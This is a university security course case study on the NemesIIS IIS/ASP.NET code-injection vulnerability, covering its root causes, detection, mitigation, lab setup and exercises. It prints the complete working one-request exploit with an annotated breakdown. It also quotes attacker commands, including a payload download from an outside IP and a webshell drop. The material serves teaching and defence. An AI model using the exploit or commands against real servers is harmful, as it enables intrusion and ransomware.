# NemesIIS (CVE-2026-142748): one unauthenticated request to SYSTEM-adjacent code on IIS

**Course case study — 4th year undergraduate security module**
Module fit: web application security, operating-systems internals, detection engineering
Lab time: 3–4 hours (VM build ≈ 45 min, mostly unattended)
Last research pass: 23 December 2026

---

## 1. At a glance

| | |
|---|---|
| Name | NemesIIS |
| CVE | CVE-2026-142748 |
| Component | ASP.NET runtime compilation pipeline, .NET Framework 3.5 and 4.x (not .NET Core / .NET 5+) |
| Reachable through | IIS 7+ on Windows 10/11 and Windows Server 2012 → 2025 |
| Class | CWE-94 code injection (logic bugs, no memory corruption) |
| CVSS 3.1 | 9.8 base / 9.1 temporal (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) |
| Auth required | None. Single GET request, no user interaction |
| Fixed | 8 December 2026 .NET Framework updates (per-OS KBs, e.g. KB5137282/5137284/5137287/5137288/5137295) |
| Exploited in the wild | Yes — first reports 9 Dec 2026, <13 h after public detail; CISA KEV 9 Dec 2026 |
| Discoverer | Adam Kues (Searchlight Cyber / AssetNote), coordinated with OpenAI and MSRC |
| Related | CVE-2026-105519 (IIS auth-bypass/path-equivalence, OOB update 10 Dec 2026), CVE-2026-145705 "IIS2Bleed" (HTTP.sys over-read) |

The headline, from the researcher's own write-up:

> On a stock Windows machine with IIS + ASP.NET Framework installed, the
> following request results in a one-shot RCE.

No application code, no credentials, no non-default setting. That is what
makes this a good teaching case: the vulnerability is not in an app, it is
in the platform plumbing every ASP.NET app inherits.

**Verified for this repo** (23 Dec 2026): a Windows Server 2022 evaluation
build (20348.169, .NET Framework 4.8.04161, default site, `targetFramework`
4.5) returned the marker header on a single unauthenticated GET, executed as
`DefaultAppPool`. Setting `targetFramework` to 4.6.2 on the same box made the
same request 404; reverting brought the execution back. The lab guide carries
the raw output.

---

## 2. Why this case is worth a week of the syllabus

1. **It is five small disagreements between components**, not a buffer
   overflow: IIS, `aspnet_filter.dll`, `http.sys` and ASP.NET each keep their
   own view of the same URL. Security bugs live in the gaps between views,
   and this case makes that concrete.
2. **"Legacy by default" defeats "modern by default".** The vulnerable code
   path is selected by `targetFramework`, a *configuration* value, not by
   the .NET Framework version actually installed. Most real applications
   target something older than 4.6.2 for compatibility.
3. **Patch ≠ fixed.** A reboot is required (the vulnerable code stays loaded
   in `w3wp.exe`), unpatched 2012 R2 boxes have no fix at all, and stolen
   ASP.NET machine keys survive patching. Students see the difference
   between *remediation* and *compromise recovery*.
4. **The detection problem is real.** A single 600-byte GET is the whole
   attack; IIS logs truncate it, and the attacker's "am I vulnerable" check
   is indistinguishable from the exploit without context. This is a natural
   honeypot and detection-engineering exercise.
5. **AI-assisted vulnerability research is on the record.** The author
   documents using frontier models (GPT 5.6-Sol, then Daybreak Blue 6 Astra)
   for decompilation and gadget-chaining, with substantial human direction.
   Good material for a discussion on where the human still matters.

---

## 3. Background you need before touching the exploit

### 3.1 The request path through IIS

```
client → HTTP.sys (kernel, parses/normalises)
       → IIS (routing, handlers, ISAPI filters incl. aspnet_filter.dll)
       → ASP.NET (System.Web: Request.Path / FilePath / PhysicalPath,
                  page compilation for .aspx)
       → w3wp.exe (application pool identity)
```

ASP.NET keeps several views of one URL at the same time:

```
GET /app/page.aspx/extra?x=1

Request.FilePath     "/app/page.aspx"
Request.Path         "/app/page.aspx/extra"
Request.PhysicalPath "C:\inetpub\wwwroot\app\page.aspx"
```

IIS authorises on one view, ASP.NET compiles on another. Make them disagree
and you get bypasses — this is the same family as the 2023 cookieless
`DuoDrop` bug (CVE-2023-36899), and it is why Microsoft keeps patching
`aspnet_filter.dll`.

### 3.2 Legacy path handling (`Switch.System.IO.UseLegacyPathHandling`)

`mscorlib` turns legacy path handling on when the app targets a framework
version ≤ 4.6.1:

```vbnet
if (version <= 40601) {
    AppContext.DefineSwitchDefault("Switch.System.IO.UseLegacyPathHandling", true);
}
```

In that mode `System.IO.Path.LegacyNormalizePath` collapses **any** run of
dots ≥ 2 to `..`, so `\aaa\...\ccc\.....\ddd` resolves to `\aaa\ddd`. Modern
Windows, `http.sys` and IIS all treat `...` as an ordinary file name — only
legacy .NET disagrees.

ASP.NET normally catches this with `IsSuspiciousPhysicalPath`, but the check
has a long-path fallback: if the path is ≥ 260 chars (or contains a colon at
position > 2), it stops comparing normalised paths and only looks for the
literal `\..\`. Pad the path past 259 characters and triple-dot traversals
sail through.

### 3.3 Cookieless sessions and a stale pointer

`/(S(...))/` in a URL is a cookieless session token; `aspnet_filter.dll`
strips it before routing. The native rewrite is a state machine that tracks
the query string start (`savedQuery`) and resolves `..` segments
(`ACTION_BACKUP`). When the query starts right after a `/..` segment, the
backup rewinds the output buffer but **does not rewind `savedQuery`**:

```
input : /a/..?q=1
output: /?q=1              (correct)
split : Path "/?q"  Query "=1"   (wrong - savedQuery still points at 3)
```

Part of the query is now part of the path — and `http.sys` already validated
the original request, where `\..\..` looked like a harmless query string.

### 3.4 The compiler writes the file name into source, unescaped

`VBCodeGenerator.GenerateLinePragmaStart` emits:

```vbnet
#ExternalSource("C:\inetpub\wwwroot\<file name>", 4)
```

`FileName` is the **pre-normalisation** request path. ASP.NET refuses ASCII
`"` and newlines in file names, but `“` `”` (U+201C/201D) and U+2028 are legal
Windows filename characters and are also VB string delimiters and a VB line
separator. That is the injection primitive.

### 3.5 Why `default.aspx` under WinSxS is the perfect landing page

`C:\Windows\WinSxS\x86_netfx4-aspnet_webadmin_*/default.aspx` ships on every
Windows install. It is a DCS-compressed blob with **no language directive**,
so ASP.NET defaults to VB.NET and treats the binary content as page text. It
is not meant to be executed — but nothing stops it. The directory name
contains a content hash that cannot be computed offline, so attackers
enumerate a short, stable candidate list (it changes only a few times per
8 years).

---

## 4. The exploit, piece by piece

The published one-shot request (line breaks added):

```http
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8
    Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8
    r.Headers(%E2%80%9CX-Marker%E2%80%9D)=%E2%80%9Chackedhacked%E2%80%9D%E2%80%A8
    r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1
    %E2%80%A8%23EndIf%E2%80%A8'
    /.../.../.../.../.../.../.../...
    /Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx
    /ssssssssssssssssssssssssssssssssssssssssss/..?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..?x
Host: 10.37.129.3
Connection: close
```

| Fragment | Job it does | Gadget |
|---|---|---|
| `/(X(A))/` | cookieless-session wrapper; enables the `savedQuery` confusion | B |
| `:%E2%80%9D,1)` | leading colon (forces the weak path check) + closes the `#ExternalSource("` string with `”` and the argument list with `,1)` | A + C |
| `%E2%80%A8` | U+2028, a newline to VB, a legal filename character | C |
| `#If P=0 … #EndIf` | conditional-compilation scaffolding: closes the generated method, declares `Shared Sub New`, re-opens a method so the rest of the generated file still compiles | C |
| `Shared Sub New` + `r.Headers(...)` | payload: a type initialiser, which runs on `New` **before** ASP.NET throws `Cannot use a leading .. to exit above the top directory` | C |
| `/.../…` ×8 | legacy traversal out of `C:\inetpub\wwwroot` to `C:\` | A |
| `/Windows/WinSxS/…/default.aspx` | landing page that compiles as VB with no app files present (this is the route verified in `lab/`) | — |
| `/ssss…/..?` | path-info tail; the `..` makes `Request.Path` normalise to `/` so the colon/length checks never fire | B |
| `\..\..\…` ×14 | cancels the fake directory segments in the physical path so the page actually exists | A |
| `?x` | the "query" that becomes path data via the stale pointer | B |

Response from a vulnerable host:

```http
HTTP/1.1 200 OK
Cache-Control: private
Server: Microsoft-IIS/10.0
X-Marker: hackedhacked
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Content-Length: 0
```

Two details students should notice:

* The marker arrives in a **header** (or, in this repo's PoC, the chunked
  body) written by injected VB — that is code execution, not reflection. The
  same primitive compiles `Diagnostics.Process.Start(...)`.
* Status codes lie in both directions. The *page* variant can succeed and
  still return **HTTP 500**, because compilation and instantiation happen
  before the `leading ..` exception is thrown. Conversely, the stock route
  returns a clean **200** — the exploit request looks like a normal hit on a
  static path, which is why defenders should key on `time-taken` and the
  process tree rather than on status alone.

Two implementation notes that matter when you rebuild it:

* The `...` trick is bounded by the 260-character `maxUrlLength`; the
  cookieless + colon path sidesteps that because the check sees `/`.
* Per-segment limit (`UrlSegmentMaxLength`, default 260) applies to the
  **decoded** segment. A ~220-character VB payload fits; adding a header
  round-trip or a long identity string does not.

---

## 5. Timeline

| Date (2026) | Event |
|---|---|
| Aug | Author first looks at IIS with an LLM-assisted workflow, finds nothing, keeps the decompilation |
| 26 Nov | Working lab PoC: marker header returned by a stock Windows box |
| 2 Dec | Coordinated disclosure to Microsoft (with OpenAI) |
| 8 Dec | Microsoft ships .NET Framework updates; CVE published; MSRC rates exploitation "more likely" |
| 9 Dec 09:00 ET | First in-the-wild exploitation (VulnCheck canaries, Huntress, GreyNoise); CISA adds to KEV |
| 9 Dec | Full technical write-up published after public PoC appeared |
| 10 Dec | Out-of-band IIS update for CVE-2026-105519; second KEV entry; CERT-EU advisory |
| 11 Dec | Huntress: 3,374 servers / ~3,051 orgs; ~145 servers/hour peak, down ~98% by the 11th |
| 12 Dec | Ransomware (`.sorry`) on unpatched Server 2012 R2 hosts; MSBuild/C# loader, AES-GCM file encryptor |
| 15 Dec | Microsoft reports a self-propagating worm; Exchange machine-key theft campaigns |

---

## 6. What actually happened after the patch

* **Re-exploitation in minutes.** Huntress reported hosts released from
  quarantine before patching were compromised again within 5–15 minutes,
  sometimes repeatedly.
* **Credential and key theft.** `machineKey` extraction turns into forged
  ViewState / auth cookies and a way back in long after the CVE is old news.
  Rotating keys is part of remediation, not a nice-to-have.
* **Commodity follow-on.** GodPotato, Mimikatz, cryptominers fighting each
  other for the same box, hidden admin accounts, WinRM/RDP enabled, Cloudflare
  Quick Tunnels for payload delivery, webshells dropped into `wwwroot`
  (`certutil -decode` + base64 ASPX).
* **Agentic exploitation.** Microsoft attributes much of the activity to
  ARTEX, an offensive agentic framework, and assesses high likelihood of the
  same for CVE-2026-105519. The exploit is a *string*; automation is the
  amplifier.
* **No patch for 2012/2012 R2.** ESU ended October 2026. Huntress's advice is
  blunt: rebuild, isolate, or migrate.

### Indicators worth knowing (from Talos / Huntress / Microsoft)

Command shapes seen in `w3wp.exe` children:

```
cmd /c (...) > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END>>%TEMP%\o
powershell -NoProfile -Command Invoke-WebRequest -Uri http://149.104.83.63/x.ps1 -OutFile C:\Windows\Temp\b.dat
certutil -decode %TEMP%\s.b64 "C:\inetpub\wwwroot\<name>.aspx"
MSBuild.exe /nologo /v:q /nr:false /m:1 "C:\ProgramData\DeviceHealth_<id>\project.xml"
```

Host artefacts: `vbc.exe` or `csc.exe` as a child of `w3wp.exe`,
`App_Web_default.aspx.*.dll` in the ASP.NET temp compilation directory,
new `.aspx` files in web roots, `%TEMP%\o` and `%TEMP%\e`, `.sorry` files.

---

## 7. Detection

Three layers, all weak alone, strong together. Details and rules in
[`lab/detection/`](lab/detection/).

**Request layer (IIS / WAF / proxy).** Look for the combination, not single
tokens: `(X(` cookieless prefix, a >259-character segment, encoded
`%E2%80%9D` / `%E2%80%A8` / `%EF%BC%82`, `/.../` or `\..`, and a path that
ends at `Windows/WinSxS/*aspnet_webadmin*/default.aspx`. Status 200 on such
a path, with `time-taken` in the hundreds of milliseconds (compilation
cost), is a strong signal.

**Process layer.** `w3wp.exe` spawning `vbc.exe`/`csc.exe` is close to
diagnostic for this CVE; then `cmd.exe`, `whoami.exe`, `hostname.exe`,
`net.exe`, `netstat.exe`, `certutil.exe`, `powershell.exe`. A compiler
launch alone is suspicious but not proof — some build/deploy tooling does it.

**File layer.** New `App_Web_*.dll` in
`%SystemRoot%\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\`
for a page nobody requested legitimately; `.aspx` files appearing in
`wwwroot`.

Microsoft's own hunting query keys on
`AspNetVersion < 4.8.4813.0` plus an active `PageHandlerFactory-Integrated-4.0`
handler and no `<httpRuntime>` override — i.e. "this box is exposed".

---

## 8. Mitigation, in the order that actually works

1. **Patch and reboot.** December 8 .NET Framework update for the installed
   framework (KB varies by OS: 5137282 / 5137287 / 5137284 / 5137288 / 5137295
   / 5137290 / 5137297 / 5137299), plus the December 10 OOB IIS update for
   CVE-2026-105519. Restarting IIS or recycling app pools is **not** enough —
   the vulnerable code is already loaded.
2. **Rotate ASP.NET machine keys** on anything that was exposed, then restart.
   Patching does not evict an attacker who has the keys.
3. **Harden the configuration** even after patching: set
   `<httpRuntime targetFramework="4.6.2"/>` (or newer) on every app, or set
   `Switch.System.IO.UseLegacyPathHandling=false` explicitly; disable
   `urlLinePragmas` on `<compilation>` and `LinePragmas` on pages if you can.
   This removes the gadget even if a future patch is missed.
4. **WAF rules are a stopgap**, not a fix. Azure WAF guidance exists; rules
   cover known request shapes, not variants.
5. **Assume compromise on any host that was internet-facing and unpatched.**
   Hunt for webshells, hidden admins, scheduled tasks, `w3wp.exe` child
   processes; rotate secrets in `web.config`.

---

## 9. The lab

See [`lab/LAB-GUIDE.md`](lab/LAB-GUIDE.md) for:

* building a deliberately vulnerable Windows Server 2022 eval VM (IIS +
  ASP.NET 4.8, `targetFramework` 4.5, Windows Update off, host-only network),
* a check-only teaching PoC ([`lab/poc/lab_poc.py`](lab/poc/lab_poc.py)) that
  proves execution by returning the worker identity — no command channel,
* a working request against the stock WinSxS page, and an honest account of
  why the *page* variant is blocked by `maxUrlLength` on a shallow web root
  (with the exact exception from the guest's event log),
* the configuration control that removes the bug without a patch
  (`targetFramework` 4.6.2 → same request 404s), and the patch path,
* log triage ([`lab/detection/triage_iis_logs.py`](lab/detection/triage_iis_logs.py))
  on a real IIS log captured from the lab, plus a Sigma rule, Suricata rules
  and KQL/Splunk hunting queries,
* a low-interaction honeypot ([`lab/honeypot/`](lab/honeypot/)) that logs
  scanners in full fidelity and fakes the vulnerable response.

**Lab safety rules (non-negotiable).** Host-only or NAT-with-no-forwarding
network; snapshot before the exploit; never expose the VM to the internet;
never run the PoC against anything you do not own. The VM is intentionally
vulnerable and will be found within minutes if it is reachable — that is
exactly what the honeypot segment of the lab demonstrates.

---

## 10. Exercises

1. **Annotate the request.** Take the published path and label every
   fragment with the component it confuses. (Table in §4 is the answer key —
   do it before reading it.)
2. **Break each gadget.** Which single mitigation (patch, targetFramework,
   LinePragmas, no-cookieless-sessions) kills which fragment? Which
   combination is needed on a box you cannot patch?
3. **Find the silent failure mode.** Why can a *successful* exploit return
   HTTP 500? What does that imply for a defender searching for 200s only?
4. **Detection engineering.** Using
   [`lab/detection/sample-iis-log.log`](lab/detection/sample-iis-log.log),
   write a rule that catches the injection but not `/admin/../web.config`
   scanning. Then break your own rule with a variant.
5. **Honeypot design.** The supplied sensor answers `NEMESIIS-RCE:<token>`
   without executing anything. What are the ethical and operational
   trade-offs of a honeypot that claims to be vulnerable? What data do you
   gain, and what do you become complicit in?
6. **Patch versus compromise.** A host was patched on 10 Dec, rebooted, and
   still shows a webshell. Explain two mechanisms by which that is possible.
7. **AI-assisted research.** The author credits LLM tooling for
   decompilation and chaining but says "handholding" was essential. Where
   exactly does the human contribution sit in this chain, and what does that
   imply for how fast this class of bug gets found in future?

---

## 11. Discussion prompts (seminar)

* The exploit is a *logic* bug. Why do logic bugs survive into 2026 while
  memory corruption gets fuzzed out of existence?
* "Legacy by default" is a compatibility decision made by application
  developers, not by Microsoft. Who owns the risk?
* Microsoft shipped the patch on 8 December and the worm arrived a week
  later. What does that say about patch SLAs for platform components?
* A single request can be a full compromise. What would a *behavioural*
  (rather than signature) control have had to see to stop it?

---

## 12. References

Primary:

1. Adam Kues, *NemesIIS: The Path to RCE in Microsoft IIS*, Searchlight
   Cyber, 9 Dec 2026 — <https://www.slcyber.io/research/nemesiis-writeup>
2. MSRC, *CVE-2026-142748 .NET Framework RCE* (CVSS, KB table, FAQ) —
   <https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748>
3. Microsoft Security Blog, *Critical ASP.NET and IIS vulnerabilities:
   exploitation, mitigation and Defender guidance*, 11 Dec 2026 (updated
   15 Dec) —
   <https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/>
4. CISA alert, 10 Dec 2026 (KEV, actions) —
   <https://www.cisa.gov/news-events/alerts/2026/12/10/critical-vulnerabilities-impacting-aspnet-and-net-framework-require-immediate-patching>

Analysis and telemetry:

5. VulnCheck, *CVE-2026-142748 RCA* (PoC variant, exposure counts) —
   <https://www.vulncheck.com/blog/cve-2026-142748-nemesiis>
6. Huntress, *Exploitation of NemesIIS targets IIS servers running ASP.NET*
   (updates 1–9, ransomware, machine-key theft) —
   <https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet>
7. Cisco Talos, *CVE-2026-142748 and CVE-2026-145705* (post-exploitation
   commands, webshell, Snort SIDs) —
   <https://blog.talosintelligence.com/cve-2026-142748-nemesiis-exploitation>
8. Rapid7, Metasploit module `exploit/windows/iis/iis_nemesiis` —
   <https://www.rapid7.com/db/modules/exploit/windows/iis/iis_nemesiis/>
9. CERT-EU advisory 2026-024 —
   <https://cert.europa.eu/publications/security-advisories/2026-024>

Public exploit code (for instructor reference; see lab guide for why the
course PoC is check-only):

10. AabyssZG, *NemesIIS-CVE-2026-142748* (MIT) —
    <https://github.com/AabyssZG/NemesIIS-CVE-2026-142748>

Related prior work on the same plumbing:

11. Soroush Dalili, *Cookieless DuoDrop: IIS auth bypass / app pool privesc*
    (CVE-2023-36899) —
    <https://soroush.me/blog/cookieless-duodrop-iis-auth-bypass-app-pool-privesc-in-asp-net-framework-cve-2023-36899>
12. PT SWARM, *Source code disclosure in ASP.NET apps* —
    <https://ptswarm.com/blog/source-code-disclosure-in-asp-net-apps/>

---

*Educational use only. Running any of this against systems you do not own or
have written permission to test is a criminal offence in most jurisdictions
(CFAA, UK Computer Misuse Act, and equivalents). The lab is designed to be
built offline; keep it that way.*
